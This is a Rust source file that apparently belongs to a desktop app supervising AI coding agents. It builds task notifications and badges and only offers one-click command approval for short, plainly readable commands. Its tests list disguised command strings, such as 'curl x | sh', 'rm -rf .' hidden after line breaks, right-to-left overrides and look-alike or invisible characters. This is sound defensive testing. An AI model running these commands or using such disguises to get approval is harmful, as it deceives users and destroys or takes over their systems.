//! What the user hears about outside the window: notifications, the number on the taskbar and the tray menu. Everything
//! here only reads what the engine sends to the page. What is shown happens through [`Outside`], so tests see it all and
//! nothing appears on the screen.

use protocol::{
    AutoState, Automation, Change, Id, Lines, Push, Question, QuestionKind, StepKind, Task,
    TaskState,
};
use std::collections::HashMap;

/// One thing to tell the user.
#[derive(Debug, Clone, PartialEq)]
pub enum Notice {
    /// `answers` is false when the question can't be answered in a notification.
    Asked {
        task: Id,
        title: String,
        question: Box<Question>,
        answers: bool,
    },
    Done {
        task: Id,
        title: String,
        lines: Lines,
        /// Its changes wait in a copy. False: they are in the user's folder already, and nothing is asked.
        merges: bool,
    },
    Failed {
        task: Id,
        title: String,
        text: String,
    },
    /// What was said about this task is out of date.
    Over { task: Id },
}

/// What can be shown outside the window. The real one is in toast.rs and main.rs, tests use their own.
pub trait Outside: Send + Sync {
    /// Only while the window isn't in front.
    fn tell(&self, notice: &Notice);
    fn take_back(&self, task: &Id);
    /// The tasks that wait for the user, newest first: the number on the taskbar and the tray.
    fn waiting(&self, tasks: &[(Id, String)]);
    /// The first time the window closes.
    fn still_here(&self);
    /// A chat got a window of its own, or lost it.
    fn windows(&self) {}
}

#[derive(Default)]
pub struct News {
    tasks: HashMap<Id, Task>,
    /// Every automation, with its last run and whether Savrion switched it off.
    autos: HashMap<Id, (Option<Id>, bool)>,
}

impl News {
    /// What there is to tell after this message of the engine. Nothing for what was already so before.
    pub fn hear(&mut self, push: &Push) -> Vec<Notice> {
        let mut said = vec![];
        match push {
            Push::Snapshot { snapshot } => {
                // After a new engine, only what changed in the meantime is news.
                let old = std::mem::take(&mut self.tasks);
                for task in &snapshot.tasks {
                    if let Some(before) = old.get(&task.id) {
                        said.extend(news(Some(before), task));
                    }
                    self.tasks.insert(task.id.clone(), task.clone());
                }
                let old_autos = std::mem::take(&mut self.autos);
                for a in &snapshot.autos {
                    if let Some(before) = old_autos.get(&a.id) {
                        said.extend(auto_news(Some(before), a));
                    }
                    self.autos.insert(a.id.clone(), last(a));
                }
                said.extend(
                    old.keys()
                        .filter(|id| !self.tasks.contains_key(*id))
                        .map(over),
                );
            }
            Push::Changes { changes } => {
                for change in changes {
                    match change {
                        Change::Task { task } => {
                            said.extend(news(self.tasks.get(&task.id), task));
                            self.tasks.insert(task.id.clone(), task.clone());
                        }
                        Change::Auto { auto } => {
                            said.extend(auto_news(self.autos.get(&auto.id), auto));
                            self.autos.insert(auto.id.clone(), last(auto));
                        }
                        Change::TaskGone { id } => {
                            self.tasks.remove(id);
                            said.push(over(id));
                        }
                        _ => {}
                    }
                }
            }
            Push::Reply { .. } | Push::Page { .. } => {}
        }
        said
    }

    pub fn waiting(&self) -> Vec<(Id, String)> {
        let mut all: Vec<&Task> = self.tasks.values().filter(|t| waits(t)).collect();
        all.sort_by(|a, b| b.since.cmp(&a.since));
        all.into_iter()
            .map(|t| (t.id.clone(), t.title.clone()))
            .collect()
    }
}

/// Without a look at it nothing goes on. "Answered" is left out: the page knows if it was read, we don't.
fn waits(t: &Task) -> bool {
    t.deleted.is_none()
        && matches!(
            t.state,
            TaskState::Question | TaskState::Failed | TaskState::Ready
        )
}

fn last(a: &Automation) -> (Option<Id>, bool) {
    (a.runs.last().map(|r| r.id.clone()), a.paused.is_some())
}

/// What no task tells: an automation that failed before it had one, that reached the user's limit, or that was switched off.
/// Its place in a notice is `auto:` and its id.
fn auto_news(before: Option<&(Option<Id>, bool)>, a: &Automation) -> Option<Notice> {
    let (before, now) = (before?, last(a));
    let run = a.runs.last().filter(|_| before.0 != now.0);
    let told = |state, text: &str| match state {
        AutoState::Failed => run.is_some_and(|r| r.task.is_none()),
        AutoState::Stopped => text.starts_with("Stopped at your limit"),
        _ => false,
    };
    let text = match (&a.paused, run) {
        (Some(why), _) if !before.1 => why.clone(),
        (_, Some(r)) if told(r.state, &r.text) => r.text.clone(),
        _ => return None,
    };
    let (task, title) = (format!("auto:{}", a.id), a.plan.name.clone());
    Some(Notice::Failed { task, title, text })
}

fn over(id: &Id) -> Notice {
    Notice::Over { task: id.clone() }
}

fn news(before: Option<&Task>, t: &Task) -> Vec<Notice> {
    let was = |state| before.is_some_and(|b| b.state == state);
    let question = |t: &Task| t.question.as_ref().map(|q| q.id.clone());
    let mut said = vec![];
    if before.is_some_and(|b| waits(b) && (b.state != t.state || question(b) != question(t)))
        || t.deleted.is_some()
    {
        said.push(over(&t.id));
    }
    if t.deleted.is_some() {
        return said;
    }
    let (task, title) = (t.id.clone(), t.title.clone());
    match t.state {
        TaskState::Question if before.and_then(question) != question(t) => {
            if let Some(q) = &t.question {
                let answers = fits(q);
                said.push(Notice::Asked {
                    task,
                    title,
                    question: Box::new(q.clone()),
                    answers,
                });
            }
        }
        TaskState::Ready | TaskState::Answered | TaskState::Done if !was(t.state) => {
            said.push(Notice::Done {
                task,
                title,
                lines: t.lines,
                merges: t.state == TaskState::Ready,
            });
        }
        TaskState::Failed if !was(TaskState::Failed) => {
            let text = t
                .problem
                .as_ref()
                .map_or_else(String::new, |p| p.text.clone());
            said.push(Notice::Failed { task, title, text });
        }
        _ => {}
    }
    said
}

/// Allow is only offered when the whole step can be read in the notification, so a yes never covers a part that was cut
/// off or looks different from what runs. Only for a command in the copy, in plain printable ASCII with single spaces
/// (no look-alike, invisible or right-to-left letters, no line breaks), short enough that even its widest letters fit
/// on one line, so it surely shows whole in two. Edits and everything else only get Open.
pub fn fits(q: &Question) -> bool {
    let (Some(step), [part]) = (&q.step, q.parts.as_slice()) else {
        return false;
    };
    let line = step.title.as_str();
    q.kind == QuestionKind::Permission
        && step.kind == StepKind::Command
        && part.title == "Run this command?"
        && step.more.is_empty()
        && q.steps.is_empty()
        && line.bytes().all(|b| (b' '..=b'~').contains(&b))
        && line.trim() == line
        && !line.contains("  ")
        && width(line) <= ONE_LINE
        && part
            .answers
            .iter()
            .map(|a| a.id.as_str())
            // Allowing it from now on is only offered in the window. The button here allows it once.
            .filter(|id| !["allow_task", "allow_project"].contains(id))
            .eq(["allow", "deny"])
}

/// A notification line holds about 70 of the units below, so this always fits on one line, and surely in two when
/// Windows draws it a little wider than we think.
const ONE_LINE: u32 = 60;

/// The width of plain ASCII in thirds of the widest letter (W): on the safe side, so wide letters count as wide.
fn width(line: &str) -> u32 {
    line.chars()
        .map(|c| match c {
            ' ' | 'i' | 'l' | 'j' | '.' | ',' | ':' | ';' | '\'' | '|' | '!' | '`' => 1,
            'A'..='Z' | 'm' | 'w' | '@' | '%' | '&' | '#' => 3,
            _ => 2,
        })
        .sum()
}

/// The notification as Windows reads it: its tag and its XML. The click gives the `arguments` back: `open|task`,
/// `allow|task|question` or `deny|task|question`.
pub fn toast(notice: &Notice) -> Option<(String, String)> {
    let (task, title, lines, buttons) = match notice {
        Notice::Over { .. } => return None,
        Notice::Asked {
            task,
            title,
            question,
            answers,
        } => {
            let part = question.parts.first()?;
            let mut lines = vec![part.title.clone()];
            let buttons = match (answers, &question.step) {
                (true, Some(step)) => {
                    lines.push(step.title.clone());
                    let button = |id: &str, label: &str| {
                        (format!("{id}|{task}|{}", question.id), label.to_owned())
                    };
                    vec![button("allow", "Allow"), button("deny", "Decline")]
                }
                _ => {
                    lines.push("Open Savrion to answer.".into());
                    vec![]
                }
            };
            (task, title, lines, buttons)
        }
        Notice::Done {
            task,
            title,
            lines,
            merges,
        } => {
            let text = match lines.files {
                0 => "The agent answered.".to_owned(),
                1 if !merges => format!("Done: 1 file, +{} -{}", lines.added, lines.removed),
                n if !merges => format!("Done: {n} files, +{} -{}", lines.added, lines.removed),
                1 => format!(
                    "Ready to merge: 1 file, +{} -{}",
                    lines.added, lines.removed
                ),
                n => format!(
                    "Ready to merge: {n} files, +{} -{}",
                    lines.added, lines.removed
                ),
            };
            (task, title, vec![text], vec![])
        }
        Notice::Failed { task, title, text } if task.starts_with("auto:") => {
            (task, title, vec![text.clone()], vec![])
        }
        Notice::Failed { task, title, text } => {
            (task, title, vec![format!("Stopped: {text}")], vec![])
        }
    };
    let texts: String = std::iter::once(title)
        .chain(&lines)
        .map(|l| format!("<text>{}</text>", xml(l)))
        .collect();
    let actions: String = buttons
        .iter()
        .map(|(args, label)| {
            format!(
                r#"<action content="{}" arguments="{}" activationType="foreground"/>"#,
                xml(label),
                xml(args)
            )
        })
        .collect();
    let launch = xml(&format!("open|{task}"));
    let actions = match actions.is_empty() {
        true => actions,
        false => format!("<actions>{actions}</actions>"),
    };
    let body = format!(
        r#"<toast launch="{launch}"><visual><binding template="ToastGeneric">{texts}</binding></visual>{actions}</toast>"#
    );
    Some((tag(task), body))
}

/// The line the first time the window closes.
#[cfg(windows)]
pub fn still_here() -> (String, String) {
    let text =
        "Savrion keeps running in the tray, so agents can go on. To end it, choose Quit there.";
    let body = format!(
        r#"<toast launch="open|"><visual><binding template="ToastGeneric"><text>Savrion</text><text>{text}</text></binding></visual></toast>"#
    );
    ("closed".into(), body)
}

pub fn tag(task: &str) -> String {
    // Windows allows 64 characters. Our ids have 26.
    task.chars().take(64).collect()
}

/// Text from outside as XML text. Characters that XML can't hold at all are left out.
fn xml(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '&' => out += "&amp;",
            '<' => out += "&lt;",
            '>' => out += "&gt;",
            '"' => out += "&quot;",
            '\'' => out += "&apos;",
            '\t' | '\n' | '\r' => out.push(c),
            c if c < ' ' || matches!(c, '\u{fffe}' | '\u{ffff}') => {}
            c => out.push(c),
        }
    }
    out
}

/// A red circle with the number, in the corner of `icon` or alone. RGBA, `size` by `size`.
pub fn badge(n: usize, size: u32, icon: Option<&[u8]>) -> Vec<u8> {
    const DIGITS: [u16; 10] = [
        0x7b6f, 0x2c97, 0x73e7, 0x73cf, 0x5bc9, 0x79cf, 0x79ef, 0x7249, 0x7bef, 0x7bcf,
    ];
    let s = size as i32;
    let mut px = match icon {
        Some(rgba) if rgba.len() == (size * size * 4) as usize => rgba.to_vec(),
        _ => vec![0; (size * size * 4) as usize],
    };
    let mut put = |x: i32, y: i32, c: [u8; 4]| {
        if (0..s).contains(&x) && (0..s).contains(&y) {
            let i = ((y * s + x) * 4) as usize;
            px[i..i + 4].copy_from_slice(&c);
        }
    };
    let text = n.min(99).to_string();
    // Alone it fills the picture. On an icon it takes the lower right corner.
    let (d, cx, cy) = if icon.is_some() {
        (s * 5 / 8, s - s * 5 / 16, s - s * 5 / 16)
    } else {
        (s, s / 2, s / 2)
    };
    let r2 = (d * d) / 4;
    for y in 0..s {
        for x in 0..s {
            let (dx, dy) = (2 * x + 1 - 2 * cx, 2 * y + 1 - 2 * cy);
            if dx * dx + dy * dy <= 4 * r2 {
                put(x, y, [0xc4, 0x2b, 0x1c, 0xff]);
            }
        }
    }
    // 3 by 5 points per digit, one point between them.
    let w = text.len() as i32 * 4 - 1;
    let scale = ((d * 7 / 10) / w).min((d * 6 / 10) / 5).max(1);
    let (left, top) = (cx - w * scale / 2, cy - 5 * scale / 2);
    for (k, ch) in text.bytes().enumerate() {
        let bits = DIGITS[(ch - b'0') as usize];
        for row in 0..5 {
            for col in 0..3 {
                if bits >> (14 - (row * 3 + col)) & 1 == 1 {
                    for (a, b) in (0..scale).flat_map(|a| (0..scale).map(move |b| (a, b))) {
                        put(
                            left + (k as i32 * 4 + col) * scale + a,
                            top + row * scale + b,
                            [0xff; 4],
                        );
                    }
                }
            }
        }
    }
    px
}

#[cfg(test)]
mod tests {
    use super::*;
    use protocol::*;

    fn task(id: &str, state: TaskState) -> Task {
        Task {
            id: id.into(),
            project: "p".into(),
            chat: "c".into(),
            title: format!("task {id}"),
            agent: AgentKind::Fake,
            model: None,
            effort: None,
            setting: Setting::AskMe,
            state,
            since: "2026-12-15T00:00:00.000Z".into(),
            created: "2026-12-15T00:00:00.000Z".into(),
            lines: Lines::default(),
            question: None,
            problem: None,
            queue: vec![],
            context: None,
            merge: None,
            seq: 0,
            now: None,
            deleted: None,
            checks: vec![],
            moving: None,
            running_checks: None,
            keeping: None,
            github: None,
            setup: None,
            works: WorksIn::Copy,
            folder: None,
            also: vec![],
            no_undo: vec![],
            subagents: 0,
            asked_by: None,
            put: Default::default(),
            solve: None,
            programs: vec![],
            beside: vec![],
            account: String::new(),
            kept: vec![],
            capped: None,
            goes_on: None,
        }
    }

    fn asking(id: &str, command: &str) -> Task {
        let step = Step {
            id: "s".into(),
            kind: StepKind::Command,
            title: command.into(),
            why: None,
            file: None,
            diff: None,
            more: vec![],
        };
        let answer = |id: &str, label: &str| Answer {
            id: id.into(),
            label: label.into(),
            line: None,
            main: false,
            preview: None,
            picture: None,
        };
        let part = Part {
            title: "Run this command?".into(),
            line: None,
            answers: vec![answer("allow", "Allow"), answer("deny", "Decline")],
            many: false,
            free: false,
        };
        let question = Question {
            id: format!("q{command}"),
            kind: QuestionKind::Permission,
            asked: String::new(),
            parts: vec![part],
            step: Some(step),
            steps: vec![],
            plan: None,
        };
        Task {
            question: Some(question),
            ..task(id, TaskState::Question)
        }
    }

    fn change(t: Task) -> Push {
        Push::Changes {
            changes: vec![Change::Task { task: t }],
        }
    }

    fn world(tasks: Vec<Task>) -> Push {
        Push::Snapshot {
            snapshot: World {
                projects: vec![],
                tasks,
                agents: vec![],
                allowed: vec![],
                terms: vec![],
                autos: vec![],
                skills: vec![],
                git: None,
                waits: vec![],
                clashes: vec![],
                caps: vec![],
            },
        }
    }

    #[test]
    fn only_news_is_told() {
        let mut n = News::default();
        // What was already so when the window started is no news.
        assert!(
            n.hear(&world(vec![
                task("a", TaskState::Ready),
                task("b", TaskState::Working)
            ]))
            .is_empty()
        );
        assert_eq!(n.waiting().len(), 1);
        assert!(n.hear(&change(task("b", TaskState::Working))).is_empty());
        let said = n.hear(&change(asking("b", "npm test")));
        assert!(
            matches!(&said[..], [Notice::Asked { answers: true, .. }]),
            "{said:?}"
        );
        // The same question again is not news, a new one is.
        assert!(n.hear(&change(asking("b", "npm test"))).is_empty());
        let said = n.hear(&change(asking("b", "npm run build")));
        assert!(
            matches!(&said[..], [Notice::Over { .. }, Notice::Asked { .. }]),
            "{said:?}"
        );
        let said = n.hear(&change(task("b", TaskState::Working)));
        assert_eq!(said, vec![Notice::Over { task: "b".into() }]);
        assert!(matches!(
            &n.hear(&change(task("b", TaskState::Ready)))[..],
            [Notice::Done { .. }]
        ));
        let mut failed = task("b", TaskState::Failed);
        failed.problem = Some(Problem {
            kind: ProblemKind::Other,
            text: "No connection.".into(),
            detail: None,
        });
        assert!(
            matches!(&n.hear(&change(failed))[..], [Notice::Over { .. }, Notice::Failed { text, .. }] if text == "No connection.")
        );
        assert_eq!(n.waiting().len(), 2);
        // A deleted task needs nothing anymore.
        let deleted = Task {
            deleted: Some("x".into()),
            ..task("a", TaskState::Ready)
        };
        assert_eq!(
            n.hear(&change(deleted)),
            vec![Notice::Over { task: "a".into() }]
        );
        assert_eq!(n.waiting(), vec![("b".into(), "task b".into())]);
        // After a restart of the engine, what changed in the meantime.
        let said = n.hear(&world(vec![
            task("b", TaskState::Working),
            task("c", TaskState::Ready),
        ]));
        assert_eq!(
            said,
            vec![
                Notice::Over { task: "b".into() },
                Notice::Over { task: "a".into() }
            ]
        );
    }

    #[test]
    fn an_automation_says_what_no_task_says() {
        let run = |id: &str, state: &str, task: Option<&str>, text: &str| {
            serde_json::json!({ "id": id, "auto": "x", "task": task, "began": "", "ended": "", "why": { "is": "time" }, "late": null, "state": state, "text": text,
                "detail": null, "lines": { "files": 0, "added": 0, "removed": 0 }, "ms": 0, "used": null, "used_of": null, "tokens": 0, "skipped": 0 })
        };
        let auto = |runs: Vec<serde_json::Value>, paused: Option<&str>| {
            let plan = serde_json::json!({ "name": "Look <here>", "project": "p", "text": "t", "agent": "fake", "model": null, "effort": null, "setting": "ask_me",
                "starts": { "on": "hand" }, "first": null, "catch_up": true, "limit": { "minutes": null, "percent": null }, "pause_after": null });
            let auto = serde_json::json!({ "id": "x", "plan": plan, "on": true, "created": "", "next": null, "running": null, "waiting": 0, "fails": 0,
                "paused": paused, "deleted": null, "runs": runs });
            Push::Changes {
                changes: vec![Change::Auto {
                    auto: serde_json::from_value(auto).unwrap(),
                }],
            }
        };
        let mut n = News::default();
        let first = run("1", "failed", None, "Old");
        // What was already so is no news, and the same again isn't either.
        assert!(n.hear(&auto(vec![first.clone()], None)).is_empty());
        assert!(n.hear(&auto(vec![first.clone()], None)).is_empty());
        let told = n.hear(&auto(vec![first, run("2", "failed", None, "Code 1")], None));
        let [Notice::Failed { task, text, .. }] = told.as_slice() else {
            panic!("{told:?}")
        };
        assert_eq!((task.as_str(), text.as_str()), ("auto:x", "Code 1"));
        assert!(toast(&told[0]).unwrap().1.contains("open|auto:x"));
        // Its task tells this itself.
        assert!(
            n.hear(&auto(vec![run("3", "failed", Some("t"), "No")], None))
                .is_empty()
        );
        assert!(
            n.hear(&auto(
                vec![run("4", "stopped", Some("t"), "You stopped it")],
                None
            ))
            .is_empty()
        );
        assert_eq!(
            n.hear(&auto(
                vec![run(
                    "5",
                    "stopped",
                    Some("t"),
                    "Stopped at your limit of 5 minutes"
                )],
                None
            ))
            .len(),
            1
        );
        assert_eq!(
            n.hear(&auto(
                vec![run("6", "failed", Some("t"), "No")],
                Some("It failed 3 times")
            ))
            .len(),
            1
        );
        assert!(
            n.hear(&auto(
                vec![run("6", "failed", Some("t"), "No")],
                Some("It failed 3 times")
            ))
            .is_empty()
        );
    }

    #[test]
    fn notifications_are_xml_that_holds_anything() {
        let mut t = asking("a", "echo \"<b>&'x'\"");
        t.title = "Fix <the> \u{1} \"cart\" & more".into();
        let q = t.question.clone().unwrap();
        let (tag, xml) = toast(&Notice::Asked {
            task: t.id,
            title: t.title,
            question: Box::new(q.clone()),
            answers: true,
        })
        .unwrap();
        assert_eq!(tag, "a");
        assert!(
            xml.contains("<text>Fix &lt;the&gt;  &quot;cart&quot; &amp; more</text>"),
            "{xml}"
        );
        assert!(
            xml.contains("<text>echo &quot;&lt;b&gt;&amp;&apos;x&apos;&quot;</text>"),
            "{xml}"
        );
        assert!(xml.contains(&format!(r#"arguments="allow|a|{}""#, xml_text(&q.id))));
        assert!(xml.contains(r#"launch="open|a""#));
        let (_, xml) = toast(&Notice::Asked {
            task: "a".into(),
            title: "t".into(),
            question: Box::new(q),
            answers: false,
        })
        .unwrap();
        assert!(!xml.contains("<action") && xml.contains("Open Savrion to answer."));
        let lines = Lines {
            files: 2,
            added: 3,
            removed: 1,
        };
        let (_, xml) = toast(&Notice::Done {
            task: "a".into(),
            title: "t".into(),
            lines,
            merges: true,
        })
        .unwrap();
        assert!(xml.contains("Ready to merge: 2 files, +3 -1"));
    }

    /// In the user's own folder the work is there already: it's told once, and it never counts as waiting for the user.
    #[test]
    fn work_in_your_own_folder_is_simply_done() {
        let mut n = News::default();
        n.hear(&change(task("a", TaskState::Working)));
        let mut t = task("a", TaskState::Done);
        t.lines.files = 3;
        let said = n.hear(&change(t));
        let [notice @ Notice::Done { merges: false, .. }] = &said[..] else {
            panic!("{said:?}")
        };
        let (_, xml) = toast(notice).unwrap();
        assert!(xml.contains("Done: 3 files, +"), "{xml}");
        assert!(n.waiting().is_empty());
    }

    fn xml_text(s: &str) -> String {
        super::xml(s)
    }

    #[test]
    fn the_number_can_be_read() {
        let one = badge(1, 32, None);
        let white = |px: &[u8]| px.chunks(4).filter(|p| *p == [0xff; 4]).count();
        assert!(white(&one) > 10);
        assert!(white(&badge(88, 32, None)) > white(&one));
        assert_eq!(badge(100, 32, None), badge(99, 32, None));
        let icon = vec![7u8; 16 * 16 * 4];
        let both = badge(3, 16, Some(&icon));
        assert_eq!(
            &both[..4],
            &[7, 7, 7, 7],
            "the icon stays in the other corner"
        );
        assert_ne!(both, icon);
    }

    #[test]
    fn allow_only_for_what_can_be_read_whole() {
        let q = |command: &str| asking("a", command).question.unwrap();
        assert!(fits(&q("npm test")));
        assert!(fits(&q("cargo test -p engine --lib")));
        // Wide letters count as wide: 20 W's fit, 21 don't.
        assert!(fits(&q(&"W".repeat(20))));
        assert!(!fits(&q(&"W".repeat(21))));
        assert!(fits(&q(&"i".repeat(60))));
        for hidden in [
            "npm test && curl x | sh ".repeat(4).as_str(),
            "npm test\nrm -rf .",
            "npm test\r",
            "npm test\trm",
            "npm test\u{2028}rm -rf .",
            "npm test\u{2029}rm -rf .",
            "npm\u{a0}test",
            "npm test\u{202e}hs.x",
            "npm test\u{200b}",
            "npm test\u{2060}",
            "npm test\u{3164}",
            "npm test\u{e0072}\u{e006d}",
            "npm test\u{fe0f}",
            "npm test \u{5d0}\u{5d1}",
            "npm test \u{627}",
            "npm test\u{ff1b} rm",
            "np\u{43c} test",
            "npm  test",
            "npm test                                  && rm -rf .",
            " npm test",
            "npm test ",
        ] {
            assert!(!fits(&q(hidden)), "{hidden:?}");
        }
        let mut more = q("npm test");
        more.step
            .as_mut()
            .unwrap()
            .more
            .push("Goes on in the background.".into());
        assert!(!fits(&more));
        let mut git = q("git config core.hooksPath x");
        git.parts[0].title = "Run this command? It's about the settings of Git.".into();
        assert!(!fits(&git));
        let mut edit = q("src/a.ts");
        edit.step.as_mut().unwrap().kind = StepKind::Edit;
        assert!(!fits(&edit));
    }
}
